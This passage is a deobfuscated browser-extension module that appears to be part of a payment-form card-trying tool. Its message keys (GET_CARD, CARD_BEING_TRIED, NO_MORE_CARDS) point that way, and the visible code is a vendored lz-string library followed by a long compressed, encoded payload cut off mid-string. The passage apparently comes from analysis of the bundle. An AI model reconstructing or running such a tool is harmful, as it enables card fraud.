// Restored from scripts/data/datainjector.js (PPG V2 extension bundle)
/**
 * OVERVIEW  : This module decodes Base91-encoded data and injects it into web page forms, likely for a browser extension that automates form filling or data injection. It uses multiple custom Base91 alphabets and caching mechanisms to efficiently process and retrieve decoded strings. The module integrates with the browser environment to access the global window object and manipulate form elements.
 * DATA      : The module primarily handles Base91-encoded strings, which it decodes into plain text for injection into form fields.
 */
"use strict";

/*
 *
 * MODULE    : Injects generated data into page forms
 * SOURCE    : recovered from obfuscated bundle (7-pass pipeline + humanize pass)
 * BEHAVIOR  : chrome.runtime.sendMessage, chrome.runtime, chrome.runtime.lastError, chrome.storage.local.get, chrome.storage.local, chrome.storage, chrome.runtime.onMessage.addListener, chrome.runtime.onMessage
 * EVENTS    : message
 * KEY DATA  : NCUIR, INJECT_DATA, GET_PAYMENT_AGENT_STATUS, PAYMENT_AGENT_REMOVE, NO_PAYMENT_AGENT_REMOVE, paymentInfo, GET_CARD, CARD_DATA, NO_MORE_CARDS, CARD_BEING_TRIED, PAYMENT_SUCCESS, PAYMENT_SUCCESS_DATA
 *
 */
var moduleFacade,
  computedNumber,
  stringCache,
  charCode,
  localState,
  _charCode,
  __charCode,
  secife,
  ___charCode,
  yIhS_Sz,
  moduleFacadeAlt;
// ── lz-string compression library (vendored copy; canonical names applied) ──
moduleFacade =
  /*
   * SUMMARY: Runs a block of module logic. Returns computed values.
   */
  (function () {
    var fromCharCode = String.fromCharCode,
      alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=",
      uriSafeAlphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+-$",
      optionsRecord = {},
      lzApi;
    /*
     * SUMMARY: Gets a character's value from an alphabet.
     */
    function getBaseValue(alphabet, character) {
      if (!optionsRecord[alphabet]) {
        var _secife;
        optionsRecord[alphabet] = {};
        for (_secife = 0; _secife < alphabet.length; _secife++)
          optionsRecord[alphabet][alphabet.charAt(_secife)] = _secife;
      }
      return optionsRecord[alphabet][character];
    }
    lzApi = {
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgument). Returns computed values.
       */
      compressToBase64: function (callArgument) {
        var compressedData;
        if (null == callArgument) return "";
        /* 6 => compression dictionary size */
        compressedData = lzApi._compress(callArgument, 6, function (charCode) {
          return alphabet.charAt(charCode);
        });
        /* 4 => padding length for base64 */
        switch (compressedData.length % 4) {
          default:
          case 0:
            return compressedData;
          case 1:
            return compressedData + "===";
          case 2:
            return compressedData + "==";
          case 3:
            return compressedData + "=";
        }
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgument). Returns computed values.
       */
      decompressFromBase64: function (callArgument) {
        /* 32 => decompression dictionary size */
        return null == callArgument
          ? ""
          : "" == callArgument
            ? null
            : lzApi._decompress(callArgument.length, 32, function (index) {
                return getBaseValue(alphabet, callArgument.charAt(index));
              });
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgument). Returns computed values.
       */
      compressToUTF16: function (callArgument) {
        /* 15 => compression dictionary size */
        return null == callArgument
          ? ""
          : lzApi._compress(callArgument, 15, function (charCode) {
              return fromCharCode(charCode + 32);
            }) + " ";
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgument). Returns computed values.
       */
      decompressFromUTF16: function (callArgument) {
        /* 16384 => decompression dictionary size */
        return null == callArgument
          ? ""
          : "" == callArgument
            ? null
            : lzApi._decompress(callArgument.length, 0x4000, function (index) {
                return callArgument.charCodeAt(index) - 32;
              });
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgument). Returns a result.
       */
      compressToUint8Array: function (callArgument) {
        for (
          var compressedString = lzApi.compress(callArgument),
            _yIhS_Sz = new Uint8Array(2 * compressedString.length),
            i = 0,
            compressedLength = compressedString.length;
          i < compressedLength;
          i++
        ) {
          var ____charCode = compressedString.charCodeAt(i);
          /* 256 => modulo for low byte */
          /* 8 => high byte of UTF-16 character */
          _yIhS_Sz[2 * i] = ____charCode >>> 8;
          /* 256 => byte value range (2^8) */
          _yIhS_Sz[2 * i + 1] = ____charCode % 256;
        }
        return _yIhS_Sz;
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgument). Returns computed values.
       */
      decompressFromUint8Array: function (callArgument) {
        var byteArray;
        if (null == callArgument) return lzApi.decompress(callArgument);
        for (
          var bytePairs = new Array(callArgument.length / 2), pairIndex = 0, pairCount = bytePairs.length;
          pairIndex < pairCount;
          pairIndex++
        )
          bytePairs[pairIndex] = 256 * callArgument[2 * pairIndex] + callArgument[2 * pairIndex + 1];
        byteArray = [];
        return (
          bytePairs.forEach(function (index) {
            byteArray.push(fromCharCode(index));
          }),
          lzApi.decompress(byteArray.join(""))
        );
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgument). Returns computed values.
       */
      compressToEncodedURIComponent: function (callArgument) {
        return null == callArgument
          ? ""
          : lzApi._compress(callArgument, 6, function (charCode) {
              return uriSafeAlphabet.charAt(charCode);
            });
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgument). Returns computed values.
       */
      decompressFromEncodedURIComponent: function (callArgument) {
        return null == callArgument
          ? ""
          : "" == callArgument
            ? null
            : ((callArgument = callArgument.replace(/ /g, "+")),
              lzApi._decompress(callArgument.length, 32, function (index) {
                return getBaseValue(uriSafeAlphabet, callArgument.charAt(index));
              }));
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgument). Returns computed values.
       */
      compress: function (callArgument) {
        /* 16 => compression dictionary size */
        return lzApi._compress(callArgument, 16, function (charCode) {
          return fromCharCode(charCode);
        });
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes 3 arguments (uncompressed, bitsPerChar, getCharFromInt). Returns a result.
       */
      _compress: function (uncompressed, bitsPerChar, getCharFromInt) {
        if (null == uncompressed) return "";
        var ____charCode,
          _____charCode,
          ______charCode,
          output = {},
          _output = {},
          __output = "",
          _Vevtl = "",
          guIjHwX = "",
          bitBuffer = 2,
          _bitBuffer = 3,
          __bitBuffer = 2,
          lookupMap = [],
          ___bitBuffer = 0,
          callArgument = 0;
        for (______charCode = 0; ______charCode < uncompressed.length; ______charCode += 1)
          if (
            ((__output = uncompressed.charAt(______charCode)),
            Object.prototype.hasOwnProperty.call(output, __output) ||
              ((output[__output] = _bitBuffer++), (_output[__output] = !0)),
            (_Vevtl = guIjHwX + __output),
            Object.prototype.hasOwnProperty.call(output, _Vevtl))
          )
            guIjHwX = _Vevtl;
          else {
            if (Object.prototype.hasOwnProperty.call(_output, guIjHwX)) {
              if (guIjHwX.charCodeAt(0) < 256) {
                for (____charCode = 0; ____charCode < __bitBuffer; ____charCode++) {
                  ___bitBuffer <<= 1;
                  callArgument == bitsPerChar - 1
                    ? ((callArgument = 0), lookupMap.push(getCharFromInt(___bitBuffer)), (___bitBuffer = 0))
                    : callArgument++;
                }
                for (_____charCode = guIjHwX.charCodeAt(0), ____charCode = 0; ____charCode < 8; ____charCode++) {
                  ___bitBuffer = (___bitBuffer << 1) | (1 & _____charCode);
                  callArgument == bitsPerChar - 1
                    ? ((callArgument = 0), lookupMap.push(getCharFromInt(___bitBuffer)), (___bitBuffer = 0))
                    : callArgument++;
                  _____charCode >>= 1;
                }
              } else {
                for (_____charCode = 1, ____charCode = 0; ____charCode < __bitBuffer; ____charCode++) {
                  ___bitBuffer = (___bitBuffer << 1) | _____charCode;
                  callArgument == bitsPerChar - 1
                    ? ((callArgument = 0), lookupMap.push(getCharFromInt(___bitBuffer)), (___bitBuffer = 0))
                    : callArgument++;
                  _____charCode = 0;
                }
                for (_____charCode = guIjHwX.charCodeAt(0), ____charCode = 0; ____charCode < 16; ____charCode++) {
                  ___bitBuffer = (___bitBuffer << 1) | (1 & _____charCode);
                  callArgument == bitsPerChar - 1
                    ? ((callArgument = 0), lookupMap.push(getCharFromInt(___bitBuffer)), (___bitBuffer = 0))
                    : callArgument++;
                  _____charCode >>= 1;
                }
              }
              0 == --bitBuffer && ((bitBuffer = Math.pow(2, __bitBuffer)), __bitBuffer++);
              delete _output[guIjHwX];
            } else
              for (_____charCode = output[guIjHwX], ____charCode = 0; ____charCode < __bitBuffer; ____charCode++) {
                ___bitBuffer = (___bitBuffer << 1) | (1 & _____charCode);
                callArgument == bitsPerChar - 1
                  ? ((callArgument = 0), lookupMap.push(getCharFromInt(___bitBuffer)), (___bitBuffer = 0))
                  : callArgument++;
                _____charCode >>= 1;
              }
            0 == --bitBuffer && ((bitBuffer = Math.pow(2, __bitBuffer)), __bitBuffer++);
            output[_Vevtl] = _bitBuffer++;
            guIjHwX = String(__output);
          }
        if ("" !== guIjHwX) {
          if (Object.prototype.hasOwnProperty.call(_output, guIjHwX)) {
            if (guIjHwX.charCodeAt(0) < 256) {
              for (____charCode = 0; ____charCode < __bitBuffer; ____charCode++) {
                ___bitBuffer <<= 1;
                callArgument == bitsPerChar - 1
                  ? ((callArgument = 0), lookupMap.push(getCharFromInt(___bitBuffer)), (___bitBuffer = 0))
                  : callArgument++;
              }
              for (_____charCode = guIjHwX.charCodeAt(0), ____charCode = 0; ____charCode < 8; ____charCode++) {
                ___bitBuffer = (___bitBuffer << 1) | (1 & _____charCode);
                callArgument == bitsPerChar - 1
                  ? ((callArgument = 0), lookupMap.push(getCharFromInt(___bitBuffer)), (___bitBuffer = 0))
                  : callArgument++;
                _____charCode >>= 1;
              }
            } else {
              for (_____charCode = 1, ____charCode = 0; ____charCode < __bitBuffer; ____charCode++) {
                ___bitBuffer = (___bitBuffer << 1) | _____charCode;
                callArgument == bitsPerChar - 1
                  ? ((callArgument = 0), lookupMap.push(getCharFromInt(___bitBuffer)), (___bitBuffer = 0))
                  : callArgument++;
                _____charCode = 0;
              }
              for (_____charCode = guIjHwX.charCodeAt(0), ____charCode = 0; ____charCode < 16; ____charCode++) {
                ___bitBuffer = (___bitBuffer << 1) | (1 & _____charCode);
                callArgument == bitsPerChar - 1
                  ? ((callArgument = 0), lookupMap.push(getCharFromInt(___bitBuffer)), (___bitBuffer = 0))
                  : callArgument++;
                _____charCode >>= 1;
              }
            }
            0 == --bitBuffer && ((bitBuffer = Math.pow(2, __bitBuffer)), __bitBuffer++);
            delete _output[guIjHwX];
          } else
            for (_____charCode = output[guIjHwX], ____charCode = 0; ____charCode < __bitBuffer; ____charCode++) {
              ___bitBuffer = (___bitBuffer << 1) | (1 & _____charCode);
              callArgument == bitsPerChar - 1
                ? ((callArgument = 0), lookupMap.push(getCharFromInt(___bitBuffer)), (___bitBuffer = 0))
                : callArgument++;
              _____charCode >>= 1;
            }
          0 == --bitBuffer && ((bitBuffer = Math.pow(2, __bitBuffer)), __bitBuffer++);
        }
        for (_____charCode = 2, ____charCode = 0; ____charCode < __bitBuffer; ____charCode++) {
          ___bitBuffer = (___bitBuffer << 1) | (1 & _____charCode);
          callArgument == bitsPerChar - 1
            ? ((callArgument = 0), lookupMap.push(getCharFromInt(___bitBuffer)), (___bitBuffer = 0))
            : callArgument++;
          _____charCode >>= 1;
        }
        for (;;) {
          if (((___bitBuffer <<= 1), callArgument == bitsPerChar - 1)) {
            lookupMap.push(getCharFromInt(___bitBuffer));
            break;
          }
          callArgument++;
        }
        return lookupMap.join("");
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgument). Returns computed values.
       */
      decompress: function (callArgument) {
        /* 32768 => decompression dictionary size */
        return null == callArgument
          ? ""
          : "" == callArgument
            ? null
            : lzApi._decompress(callArgument.length, 0x8000, function (index) {
                return callArgument.charCodeAt(index);
              });
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes 3 arguments (loopCounter, resetValue, getNextValue). Returns computed values.
       */
      _decompress: function (loopCounter, resetValue, getNextValue) {
        var i,
          w,
          bits,
          mask,
          maxpower,
          power,
          c,
          contextDictionary = [],
          contextEnlargeIn = 4,
          iuryd75 = 4,
          contextNumBits = 3,
          contextEntry = "",
          contextResult = [],
          context = {
            val: getNextValue(0),
            position: resetValue,
            index: 1,
          };
        for (i = 0; i < 3; i += 1) contextDictionary[i] = i;
        for (bits = 0, maxpower = Math.pow(2, 2), power = 1; power != maxpower;) {
          mask = context.val & context.position;
          context.position >>= 1;
          0 == context.position && ((context.position = resetValue), (context.val = getNextValue(context.index++)));
          bits |= (mask > 0 ? 1 : 0) * power;
          power <<= 1;
        }
        switch (bits) {
          case 0:
            for (bits = 0, maxpower = Math.pow(2, 8), power = 1; power != maxpower;) {
              mask = context.val & context.position;
              context.position >>= 1;
              0 == context.position && ((context.position = resetValue), (context.val = getNextValue(context.index++)));
              bits |= (mask > 0 ? 1 : 0) * power;
              power <<= 1;
            }
            c = fromCharCode(bits);
            break;
          case 1:
            for (bits = 0, maxpower = Math.pow(2, 16), power = 1; power != maxpower;) {
              mask = context.val & context.position;
              context.position >>= 1;
              0 == context.position && ((context.position = resetValue), (context.val = getNextValue(context.index++)));
              bits |= (mask > 0 ? 1 : 0) * power;
              power <<= 1;
            }
            c = fromCharCode(bits);
            break;
          case 2:
            return "";
        }
        for (contextDictionary[3] = c, w = c, contextResult.push(c); ;) {
          if (context.index > loopCounter) return "";
          for (bits = 0, maxpower = Math.pow(2, contextNumBits), power = 1; power != maxpower;) {
            mask = context.val & context.position;
            context.position >>= 1;
            0 == context.position && ((context.position = resetValue), (context.val = getNextValue(context.index++)));
            bits |= (mask > 0 ? 1 : 0) * power;
            power <<= 1;
          }
          switch ((c = bits)) {
            case 0:
              for (bits = 0, maxpower = Math.pow(2, 8), power = 1; power != maxpower;) {
                mask = context.val & context.position;
                context.position >>= 1;
                0 == context.position &&
                  ((context.position = resetValue), (context.val = getNextValue(context.index++)));
                bits |= (mask > 0 ? 1 : 0) * power;
                power <<= 1;
              }
              {
                contextDictionary[iuryd75++] = fromCharCode(bits);
                c = iuryd75 - 1;
                contextEnlargeIn--;
              }
              break;
            case 1:
              for (bits = 0, maxpower = Math.pow(2, 16), power = 1; power != maxpower;) {
                mask = context.val & context.position;
                context.position >>= 1;
                0 == context.position &&
                  ((context.position = resetValue), (context.val = getNextValue(context.index++)));
                bits |= (mask > 0 ? 1 : 0) * power;
                power <<= 1;
              }
              {
                contextDictionary[iuryd75++] = fromCharCode(bits);
                c = iuryd75 - 1;
                contextEnlargeIn--;
              }
              break;
            case 2:
              return contextResult.join("");
          }
          if (
            (0 == contextEnlargeIn && ((contextEnlargeIn = Math.pow(2, contextNumBits)), contextNumBits++),
            contextDictionary[c])
          )
            contextEntry = contextDictionary[c];
          else {
            if (c !== iuryd75) return null;
            contextEntry = w + w.charAt(0);
          }
          contextResult.push(contextEntry);
          contextDictionary[iuryd75++] = w + contextEntry.charAt(0);
          w = contextEntry;
          0 == --contextEnlargeIn && ((contextEnlargeIn = Math.pow(2, contextNumBits)), contextNumBits++);
        }
      },
    };
    return lzApi;
  })();
"function" == typeof define && define.amd
  ? define(function () {
      return moduleFacade;
    })
  : "undefined" != typeof module && null != module
    ? (module.exports = moduleFacade)
    : "undefined" != typeof angular &&
      null != angular &&
      angular.module("LZString", []).factory("LZString", function () {
        return moduleFacade;
      });
computedNumber = void 0x0;
(
  /*
   * SUMMARY: Runs a block of module logic. Returns computed values.
   */
  function () {
    var compressedData =
        '\u15E1\u6C29\u416C\u0680\u4B30\u5823\u704D\u40A4\u0128\u020C\u4098\u2120\u7920\u1623\u7423\u5320\u1360\u27A0\u2D21\u0A21\u558C\u6041\u4021\x9E\u0178\xE8\u0430\u0800\u0600\u06F0\x90\u04B0\u0494\u676A\u69A0\u4059\u4024\u4026\u405D\u585FQ\u2520\u2A61\u444B\u7A20\u2823\u6854\u4024\u5020\u7243\u11A6\u5D60\u19A0\u0DE0\u1563\u6037\u1154\u4072\u06CB8\u402D\u7630\u03C8\x8D\u2270\u2880\u28A0\u09E2\u026F\u3566\u2164\u0164\u383E\u1569\u1820\u187E\u402D\u32A4\u522A\u5820\u5271\u0B3CO\u4025\u4079\u1486\u0421\u7524\xE6\u4E20\u17DF\u1920\xC0\u01C7\u7B34d\u51F4\u4AA0\u32B4\u0736\u402B\u5047\u7419\u47A5\u52A8\u7642\u0EA2\u602C\u4CA3\u5321\u6B21\u0841\u53C6\u6B20\u1CD5$\u462A\u41F3\u3710\u0AFC\xBC\x97\u019D\u5607\u0B10\u06B0\u114A*\u4A40\u0152\u50E0\u10F3\u45C2\u4195\u285A\u31FA\u686A\u0177\u4603\u2820\u3520\u048D\u72A4\u0D80\u52AC\u4418B\u2EFD\u4021\u1530\u0826\u442C\u645C\u0820\u6202\u1290\u4931\u0131\u7420\u6E45\u1706\u1AC1\u1270\u4D60\xD9\u08B5\u2F25\u2020\u195A\u0F28\u0817\u3E14\u4423\u21C7\u08A6\u5334\u066C\u4874\u6427\u4023\u7065\u2C3E\u5267\u2975\u1989\u0968\u1268\u2450\u5BA8\u5C09\u2F64\u1BE1\u09B1\u1861\u0768\u6149\u1935\u11A6\u6915\u6230\u07C9\u6AA8\u2E93\u1AA7\u2AB8\u2021\u5AA4\u252C\u14A2\u11A9\u3820\u6C4E\u0822\u164B\u7CC8\u012A\u0240\xEE\u1BCD\u0810\u6A0E\u4427\u4397\u2353\u0832\u46F1\u3D48\u01C6\u1A2D\u0820\u5928\u16A9\u21D8\u2E55\u18C3\u41C9\u7442\u0C21\u5291\u7A97\u48A8\u4020\u0624\u2873\u0940\u088E\xC9\u04EB\u26E2\u37AB\u2F30\u0A63\u5B72\u45FB\u0A22\u6768\u323C\u228A\u2778\u22A1\u6B0C\u7B45\u49A2\u0482\u7175\u76B0\u7030\u104C\u425D\u3C20\u234A\u0706\u4951\u4A34\u28A3\u0AD5\u5647\u0451\u6068\u1429\u4170\u18E3\u5103\u24A0\u21C6\u2BEA\u60A9\u2647\u7894\u34A5\xA1\u3FAA\u091E\u21C0\u01F9\u344F\u0760\u3D57\u4762\u3A25\u1799\u4847\u24E9\u0FCE\u0339\u3440\u4419\u1848\u449D\u6860\u0735\u18C8\u0224\u6114\u2883\u56CF\u1842\u44E2\u1CB4\u2083\u1FE4\u48C8\u0563\u3895\u1EE7\u22C2\u13C3\u287A\u5007\u5125\u0B75\u3C5D\u0567\u2082\u5124\u543A\u0CB4\u702D\u18C3\u4622\u58C4\u54FE\u1524\u5463\u5354\u48B8\u5EE7\u7064\u4564\u6295\u17A7\u2271\u0366\u54F3\u1EE3\u290F\u13C3\u0108\u2706\u2E4A\u0A44\u08D4\u13A7\u0858\u1303\xE8\u1EAD\u50E2s\u12CF\u1CE5\u3C4E\u0DC4\u74FE\u1840\u10B9\u5343\u4A4E\u1354\u702B\u0A40\u2CF2\u0A46\u491C\u12B3\u2864\u5AA4\u242B\u0EAF\u32E1\u1216\u70C0\u56A7\u3063\u4085\u08C1\u1325\u0CB9\u18C5\u3042\u0567\u32D0\u5A87\u508E\u1DB3\u0108\u0886\u1464\u4621\u4060\u4766\u14C0\u54E5\u50E0\u1F67\u08F2\u0425\u08B8\u056C\u4822\u4364\u0A50\u16A4\u1C25\u1EAB]\u0897\u7114\u2022\u5932\u05B3\u0B78\u763B\u4148\u1D3D\u50E0\u05A8\u3898\u2521\u53F4\u6F32\u2160\u3523\u6250\u4FFA\u3286\u4AAA\u0132\u47E8\u39A0\u4C3C\u5060\u77F4\u61F4\u31BD\u03D2\u6CDD\u4BC1\u0828\u3098\u6938\u2270\u05BA\u336C\u7D33\xD6\u4C78\u22F8\u7A5D\u01F6\u3222\u1100\u7D3A\u6368\u6F34\u6B28\u41FA\u3088\u6128\u3114\u4ABD\u0898\u2D31\u79C8\u5EAD\u6030\u77B3\u1943\u47E7\u227C\u28B2\u7228\u21E8\u4A7C\u21EC\u2A68\u533E\u6310\u0838\u693E\u2D69\u6228\u1222\u0268\u26E9\u0888\u6A2A\u030C\u50A6\u71BE\u6154\u0B89\u1B6C\u29D0\u5A2B\u2B6C\u322C\u3059\u69BF\u55B1\u08A3\u5130\u3231\u03C2\u21FE\u3892\u6437\u4164\u463D\u08B0\u4C33\u1AA8\u4BA8\u4B40\u4BB3\u4398\u36AE\u59AA\u29A4\u4132\u3AE5\u4250\u4AB0\u23E6\u7459\xA0\u0F35\u03FB\u02B2\u4148\u4C2C\u33D2\u0235\u72DC\u5427\u5408\u227C\u20C8\u31A0\u33A8\u4CA4\u30A0\u44BE\u6130\u1C34\u12D0\u0D27\xE0\u5B3F\u41F2\u762C\u0270\u38F1\u2430\u1541\u6790\u6F31\u40A0\u172C\u3060\u543D\u71E6\u1C32\u412E\u253B\u4418\u4BBB\u42D0\u4437\u32BC\u2260\u2A5E\u36AC\u02F8\u28A6\u02A8\u4377\u6D32\u082E\u2B24\u1C2A\u11A0\u5078\u2284\u5E2E\u2A3D\u08BB\u621C\u6F2D\u6310\u642C\x98\u7331d\u4CED\u2054\u5327\u51AA\u6C9B\u21B0\u0BA6\u693E\u43CC\u5128\u3A9F\u0668\u6E3A\u31B0\u0893\u7C47\u01C8\u1BA5\u788F\u0660\u06AE\u611A\xB8\u1E24\u3608\u4DE0\u5436\u5098\u3D34\u206B\u4370\u5B2B\u2064\u0B30\u02A0\u402A\u1302\u415A\u1268\u3023\u0C77\u4660\u5DA7\u78E5\u0A30\u1A23\u2103\u08A3\u5A48\u22A8\u2B21d\u04E8\u4AA3\u5070\u0990\u5ABA\u42B4\u1522\u1F5B\u63F8\u3062\u1241\u52A0\u47E4\u044B\u2FE1\u5C2C\u420C\u0183\u103D\u3132\u0F66\u4C28\u0338\u6F29\u28BD\u6BD5\u3632\u2130r\u5051\u20D8\u2EE2\u0C7D\u42A0\u034F\u60AF\u4E40\u7A60\u407C\u14F2\u675B\u13D3\u2325\u3C73\u03AC\u2A27\u28E1\u0621\u2F3D\u4978\u0721\u7E4F\u0303\u1127\u3C6E\u0240\u5E26\u1440\u0C30\u02A5\u2462\u3DB3\u2420\u51F6\u1514\u5C44\u4628\u7D23\u66E1\u0669\u6828\u09D8\u0892\u4220\u6160\u1467\u7040\u2524\u6C37\u515D\u0468\u0A36\u0171\u1463\u7C3D\u311E\u2763\u125F\u3190\u75A9\u2850\u0EA0\u6923\u20B4\u0D60\u6E48\u1340\u0466H\u4038\u3AE0\u14F3a\u2C3F\u414A\u034A\u4134d\u3D30\u6874\u0650\u21A6\u68FE\u0DAC\u14B8\u4950\u12C3\u785B\u03F0\xC7\u6862\u2418\u2CEF\u50F0\u2000\u72B1\u41B0\u1862\u2A5D,\u1B67\u7D48\u4190\u7F26\u7081\u2D41\u1539\x9A\u0378\u6E5A\u0964\u3E56\u5832\u0630\u4122\u70A8\u0C70\u3732\u221E\u4180\u3420\u53C2\u3226\u0422\u4190\u06A5\u7D08\u09F2\u7528\u30A9\u0240\u266B\u18AB\u14A7\u706C\u0800\u2422\u4CFE\u0DE1\u0238\u5163\u0922\u2A51\u0390\u0DE2\u285F\u45D0\u7661\u70E8\u08A1\u7C2A\u62B6\u57CB\u385E\u42C0\u2664\u306C\u0600\u0F2D\u610F\u01C1\u68AF\u71F0\u3108\u67C0\u4250\u0EA3\u1076\u07D6\u6428\u6064\u5660\u3D3F\u618C\u0422\u5054\u61E6\u1C84\u503D\u05BC\u28A8\u3A31\u4048\u02AA\u01AA\u1EEB\u5E20\u6108\u3B47\u5128\u0244\u2826\u2058\u0468\u1646\u71FE\u1109\u6B21\u0310\u3720\u4444\u5388\u21AB\u3108\u2169\u663F\u2144\u0C80\u4846\u33C2\u1425\u026A\u0710\u47EA\u30C1\u0894\u6326\u013B\u5861\u5C5A\u13D2\u0161\u686A\u4580\u38ED\u0C3A\u05ED\u25AC\u4025\u09C7,\u0380\u4462\u2894\u1190\u3AC9\u20E2\u0941\u123B\u010A\u1122\u0420\u5368\u1922\u0267\u6760\u3023\xCF\u0919\u18BF\u6060\u0F42\u3843\u0328\u16C6\u208A\u06C0\u3027\u0C25\u0810\u6A2A\u0214\u16A2\u183F\u6132\u24A3\u1756\u4088\u21E6\u50A2\u0E80\u4435\u71AA\xC2\u1057\u026C\u1925\u6C71\u05F8\u0824\u1CAC\u0841\u0E27\u51CC\u0961\u71C5\u23D0\u2303\u468D\u2598\u5E2A\u104F\u4A20\u5120\u29B0\u1330\u225B\u01F6\u06A0\u2B0A\u0460\u13B6\u684E\u0B61\u212C\u30F4\u0722\u3131\u0347\u0781\u2E89\u0110\u4C68\u4906\u0221\u2F36\u0290\u0A23\u4C3B\u4340\u2237\u7896\u7598\u1029\u6914\u26F5\u52CA\u11F1\u1CE3\u2628\u0100\u2B25\u509C\u5418\u7F24\u209F\u0649\u687B\u4122\u2A42\u6C49\u419A\u1922\u0E8C\u478E\u0DB4\u50D8\u09A9\u0820\u4174\u28B3 \u5286\u3221\u4A77\u4366\u532B\u5B0C\u4169\u0235\u7136\u4CB1\u7478\u50DF\u1FE0\u0A66\u06ED\u4BA8\u4857\u0944\u63CA\u117E\u0703\u7834\u2290\u3B86\u2D0F\u01E0\u732B\u35C1\u6E40\u75A3\u61A4\u1120\u529B\u021C\u2A21\x9A\u0168\u22AE\u7ABD\u0A80\u4435\u41D8\u1D33\u385E\u29AA\u3726\u309F\u0764\u4EA4\u5060\u48E0\u0321\u4B79\u2AE1\u402A\u41E6\u0462\u5F3C\u4770\u21EF\u49A2\u0320\u0435\u015A\u0768\u0522\u6270\xC4\u4869\u74D8\u1EAD\u10FC\u098C\u7141\u3025\u12A0\u6031\u12A2\u34A3\u0E80\u44EA\u7A46\u189B\u5960\u2593\u1164\u0D05\u4539\u0418\u30CC\u2476\u0762\u0226\u1916\u0131\u1429\u4626\u15C8\u54B9\u0398\u0656\u7B2A\u2550\u742D\u10AF\u4C21\u06A1\u302A\u1A63\u263A\u4EA4\u1F0B\u5494H\u322E\u40B5\u0AA1\u4120\u10B4\u1863\u68CF\u43A8\u3026\u706B\u4801\u787A\u0484\u0841\u5637\u48E5\u0882\u3A40\u42A8\u0AB6\u0470\u2110\u4BA9\u4CA8\xD1\u6823\u6150\u0893\u0A39L\u3065\u041B\u5445\u2F8E\u42C8\u0314\u6D34\u0996\u1121\u5A49\u2F20\u3D25\u330F\u0AA2\u2492\u47B2\u06AE\u190A\u10C0\u13C0\u404D\u43D0\u34A3\u5658\u3A40\u21AC+\u02C0\u6A4E\u5A14\u0760\u0A54\u6054\u3EA1\u5C57\u0338\u06A2\u20C8\u0FC0\u6D2E\u1916\u1122\u384B\u602C\u35A0\u649E\u2A24\u4AA0\u68C8\u0520\u43B3\u4208\u0570\u587F\u63B8\u3A26\u1484\u0550\u4CEA\u610F\u08A0\u3D22\u1025\u1003\u5023\u2380\u6D24\u2077\u46D0\u0160\u28B5\u09B8\u3EB1T\u16A2\u210F\u0240\u0BE7\u2055\u0762\u4428\u3AA7\u2051\u0922\u1094\u0ED2\u7832\u011B\u5D62\u1BD7\u0224\u5E21\u504A\u5F65\u6630\u7530\u0CB2\u685F\u4244\u17DE\u708E\u0338\u6A28\u7CB9\u0CA0\u02A7\u20E5\u0997\u7579\u47D2\u3163\u348E\u04E8\u4E2D\u1C86\u1DE0\u2614\u2208\u47F7\u682F\u2434\u219E\u5896\u2120\u5354\u0463\u4D80\u75B1\u021C\u0221\u494E\u6164\u1104\u0852\u2660\u21A9\u20A8\u0F11\u193A\u6040\u15FE\u2439\u0250\u2EE1\u4051\u2240\u5DAD\u708A\u3E2A\u643D\u05A0\u15FE\u315A\u1284\u3F27\u2276\u0170\u43C1\u705D\u09B9\u5E37\u414A\u0EF3\u50C6\u3244\u29A9\x94\u2238\u2524\u0F0C\u08E1\u5437\u3158\u0ED2\u1F3A\u5250\u0A25\u5080\u42F4\u2641\u4631\u40B4\u02A0\u0F63\u50B1\u10C3\u4764\u1781\u1433\u0868\u0500\u2861\u5275\u70AC\u07F0\u2721\xFC\u2E89\u1231\u181A\u0EA2\u4060\u45F8\u0122\u1028\u085D\u0620\u16C2\u072E\u5023\u04EC\u1C73\u3835\xB8\u0780\u0921\u082D\u20B4\u0238\u3ECA\u443B\u60BD\u0223\u2D22\u25ED\u20A3\u4780\u2D22\u052C\u311E\u2600\u2B20\u0624\u402D\u3550\u1AA2\u7839\u331C\u1600\u7F26\u0458\u21C2\u09A0\u38A6\u245E\u44B8\u06C0\u3F9B\u2C2B\u2911\u70A8\u0921\u33AF\u7084\u0524\u0463\u263D\u7C9F\u02EE\u3B21\u013D\u4873\u2521\u2322\u382D\u50A8\u0480\u0422\u4425\u2066\u0560\u2BE0\u223C\u2066\u0530\u35A2\u1F31\u10F6\u03CF\u10E0\u1BF8\u76A5\u74E8\u1C81\u1926\u7092\u0838\u1923\u0237\u4091\u4223\u3A23\u06A0\u5119\u20D8\u1179\u3DF3\u1101\u2784\u30A3\u5131\u108E\u0762\u1141\u482B\u28BD\u023C\u2221\u3531\u7884\u0730\u2DA4\u1A2C\xFC\u04EC\u1422\u3E65\u603E\u3170\u3FA0\u5C2C\x83\u03D4\u30A1\u452C\u48D6\u0910\u0161\u3D7E\u6C59\u1388\u3D32\u3A26\xB4\u0524\u38DB\u5125\u60C0\u449C\u05DB\u4428\u08EE\u47D6\u06A2\u1F30\u1AE9\u54EC\u2840\u542C\u2ED6\u023C\u3D32\u3826\u70C6\u04CF\u3A23\u2C24\u7493\u2633\u28BB\u0231\u108B\u0CB0\u1AA2\u18EB\u61FC\u0780\u35A2\u5043\u20E1\xA0\u238B\u2C23\u7906\u0620\u1F1A\u427D\u090E\u0DD0\u0161\u3DE2\u1030H\u12A0\u163D\u4106\u02A0\u0B64\u3C2F\u3E81\u57C0\u10C9\u6B2E\u18CF2\u12A0\u7BF7\u30CF\u02A8\u2862\u1027\u61CC\u0334\u2D22\u2A36\u60BC\xED\u3B42\u3E54\u54E5\u0560\u2522\u5E20\u4022\u4430\u2402\u6773\u10C0\u